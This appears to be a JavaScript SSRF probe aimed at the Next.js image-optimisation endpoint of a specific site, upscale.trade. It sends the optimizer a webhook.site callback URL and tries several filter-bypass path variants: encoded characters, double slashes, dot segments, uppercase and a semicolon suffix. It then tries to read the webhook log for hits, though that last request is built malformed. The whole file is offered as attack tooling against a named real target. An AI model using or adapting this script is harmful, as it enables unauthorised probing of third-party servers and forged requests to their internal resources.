const B='https://upscale.trade';const W="564a91b6-58fb-4c88-9459-ab87af29492a";
const enc=encodeURIComponent('https://webhook.site/'+W+'/opt.png');
async function g(tag,path){try{const r=await fetch(B+path,{redirect:'manual',headers:{'user-agent':'Mozilla/5.0'}});const t=await r.text();console.log('PROBE',tag,'STATUS',r.status,'LEN',t.length,'BODY',t.slice(0,120).replace(/\s+/g,' '));}catch(e){console.log('PROBE',tag,'ERR',String(e).slice(0,120));}}
(async()=>{
 await g('opt_plain','/_next/image?url='+enc+'&w=64&q=75');
 await g('opt_enc_f','/%5fnext/image?url='+enc+'&w=64&q=75');
 await g('opt_enc_slash','/_next%2fimage?url='+enc+'&w=64&q=75');
 await g('opt_dslash','/_next//image?url='+enc+'&w=64&q=75');
 await g('opt_dot','/_next/./image?url='+enc+'&w=64&q=75');
 await g('opt_up','/_NEXT/image?url='+enc+'&w=64&q=75');
 await g('opt_local','/_next/image?url='+encodeURIComponent('/about-us/blob.png')+'&w=64&q=75');
 await g('opt_semi','/_next/image;.png?url='+enc+'&w=64&q=75');
 await g('wh','https://webhook.site/token/'+W+'/requests?sorting=newest');
})();
